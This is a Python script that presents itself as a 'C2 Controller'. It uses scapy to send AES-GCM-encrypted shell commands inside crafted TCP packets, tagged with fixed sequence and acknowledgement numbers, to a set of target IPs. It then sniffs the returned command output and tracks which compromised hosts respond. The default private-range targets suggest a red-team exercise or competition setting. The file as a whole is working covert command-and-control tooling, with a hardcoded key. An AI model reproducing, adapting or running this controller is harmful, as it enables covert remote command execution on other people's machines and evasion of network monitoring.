from scapy.all import *
import threading
import sys
from time import sleep

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

SECRET_KEY = b'38bbbb78a3c265fb8e1215bebeff1121'  # Change this in production!
aesgcm = AESGCM(SECRET_KEY)
NONCE_SIZE = 12

# Track which IPs responded
responded_ips = set()
all_target_ips = set()
last_command = "whoami"  # Default command for checking responsiveness

# Gets list of interfaces with active ip
def get_active_interfaces():
    active_interfaces = []

    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip and ip != '0.0.0.0':
            active_interfaces.append(iface)

    return active_interfaces

# Encrypts message
def encrypt_message(message):
    nonce = os.urandom(NONCE_SIZE)
    encrypted = aesgcm.encrypt(nonce, message.encode(), None)
    return nonce + encrypted

# Decrypts message
# this is AES GCM so it's authenticated as well
def decrypt_message(encrypted_data):
    if len(encrypted_data) < NONCE_SIZE:
        raise ValueError("Message too short")

    nonce = encrypted_data[:NONCE_SIZE]
    ciphertext = encrypted_data[NONCE_SIZE:]

    try:
        decrypted = aesgcm.decrypt(nonce, ciphertext, None)
        return decrypted.decode()
    except:
        raise ValueError("Authentication failed")


def packet_handler(packet, ips):
    # Fixed seq and ack just reduce number of packets we have to parse
    if IP in packet and packet[IP].dst in ips and TCP in packet and packet[TCP].seq == 67 and packet[TCP].ack == 67 and Raw in packet:
        try:
            msg = decrypt_message(packet[Raw].load) # decrypt message - command after being run
            src_ip = packet[IP].src
            if src_ip in all_target_ips:
                responded_ips.add(src_ip)
                print(f"[{src_ip}] $ {msg.strip()}")
        except:
            pass

def start_sniffing(ips):
    # Listen on all interfaces for tcp packets
    sniff(filter="tcp", prn=lambda packet: packet_handler(packet, ips), store=0, iface=get_active_interfaces())


def send_command(payload, target_ip):
    ip = IP(dst=target_ip)
    tcp = TCP(dport=random.randint(1, 2**16-1), sport=random.randint(1, 2**16-1), seq=67, ack=67) # Ports don't matter - set them to whatever
    packet = ip/tcp/encrypt_message(payload) # Craft the packet with an encrypted payload
    send(packet, verbose=0)

def send_command_to_all(payload, target_ips):
    """Send command to all target IPs"""
    global last_command
    last_command = payload
    print(f"Sending command to {len(target_ips)} targets: {payload}")
    # Don't clear responded_ips here - we want to track all responsive IPs over time

    for target_ip in target_ips:
        try:
            send_command(payload, target_ip)
            sleep(0.01)  # Very small delay between sends
        except Exception as e:
            print(f"Error sending to {target_ip}: {e}")

def check_all_boxes():
    """Send a command to check responsiveness of all boxes"""
    print("Checking responsiveness of all targets...")
    send_command_to_all("whoami", list(all_target_ips))
    sleep(3)  # Wait for responses

def print_status():
    """Print status showing which IPs responded and which didn't"""
    print("\n" + "="*50)
    print("STATUS:")
    print("="*50)

    responsive_ips = sorted(responded_ips)
    non_responsive_ips = sorted(all_target_ips - responded_ips)

    print(f"\n✓ RESPONSIVE IPs ({len(responsive_ips)}):")
    for ip in responsive_ips:
        print(f"  {ip}")

    print(f"\n✗ NON-RESPONSIVE IPs ({len(non_responsive_ips)}):")
    for ip in non_responsive_ips:
        print(f"  {ip}")

    print(f"\nSummary: {len(responsive_ips)}/{len(all_target_ips)} IPs responded")

def expand_ip_pattern(pattern):
    """Expand IP patterns like 192.168.[1:3].11"""
    if '[' not in pattern and ']' not in pattern:
        return [pattern]

    # Find the range pattern
    start_idx = pattern.find('[')
    end_idx = pattern.find(']')
    range_part = pattern[start_idx+1:end_idx]

    # Parse the range
    if ':' in range_part:
        start, end = map(int, range_part.split(':'))
        ips = []
        for i in range(start, end + 1):
            ip = pattern[:start_idx] + str(i) + pattern[end_idx+1:]
            ips.append(ip)
        return ips
    else:
        # Single number in brackets
        return [pattern[:start_idx] + range_part + pattern[end_idx+1:]]

def parse_targets(target_spec):
    """Parse target specification which can be a single IP, multiple IPs, or patterns"""
    targets = []

    # Split by space or comma
    if ' ' in target_spec:
        parts = target_spec.split()
    elif ',' in target_spec:
        parts = target_spec.split(',')
    else:
        parts = [target_spec]

    for part in parts:
        part = part.strip()
        if part == 'all':
            # Add all default IPs
            targets.extend(generate_default_ips())
        elif '[' in part and ']' in part:
            # Expand pattern
            targets.extend(expand_ip_pattern(part))
        else:
            # Single IP
            targets.append(part)

    return list(set(targets))  # Remove duplicates

def generate_default_ips():
    """Generate all default target IP addresses"""
    target_ips = []

    # 10.0.[1:3].13
    for i in range(1, 4):
        target_ips.append(f"10.0.{i}.13")

    # 192.168.[1:3].10, 192.168.[1:3].11, 192.168.[1:3].12
    for network_third in range(1, 4):
        for host_fourth in [10, 11, 12]:
            target_ips.append(f"192.168.{network_third}.{host_fourth}")

    return target_ips

def main():
    if len(sys.argv) > 1:
        # If IPs specified as command line arguments
        target_spec = ' '.join(sys.argv[1:])
        target_ips = parse_targets(target_spec)
    else:
        # Use all default IPs
        target_ips = generate_default_ips()

    all_target_ips.update(target_ips)

    print("C2 Controller - Multi-Target Mode")
    print("=" * 40)
    print(f"Targeting {len(target_ips)} IP addresses:")
    for ip in sorted(target_ips):
        print(f"  {ip}")
    print("\nCommands:")
    print("  <command>          - Run command on all targets")
    print("  targets <spec>     - Change targets (e.g., 'targets 192.168.[1:3].11')")
    print("  targets all        - Reset to all default targets")
    print("  status             - Check and show responsive targets")
    print("  exit               - Exit program")
    print("=" * 40)

    # get local ips so that we only parse packets that are ours
    local_ips = []
    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip != '0.0.0.0':
            local_ips.append(ip)

    thread = threading.Thread(target=lambda: start_sniffing(local_ips), daemon=True)
    thread.start()

    # Get user input forever
    while True:
        try:
            cmd = input('\n$ ')
            cmd = cmd.strip()

            if cmd == 'exit':
                exit(0)
            elif cmd == 'status':
                # Always check responsiveness when status is called
                check_all_boxes()
                print_status()
            elif cmd.startswith('targets '):
                new_target_spec = cmd[8:].strip()
                new_target_ips = parse_targets(new_target_spec)
                all_target_ips.clear()
                all_target_ips.update(new_target_ips)
                responded_ips.clear()  # Clear response history for new targets
                print(f"Targets updated to {len(new_target_ips)} IPs:")
                for ip in sorted(new_target_ips):
                    print(f"  {ip}")
            elif cmd:
                # Regular command - send to all targets
                send_command_to_all(cmd, list(all_target_ips))
                # Wait a bit for responses to come in
                sleep(2)

        except KeyboardInterrupt:
            print("\nExiting...")
            exit(0)
        except Exception as e:
            print(f"Error: {e}")

if __name__ == '__main__':
    main()
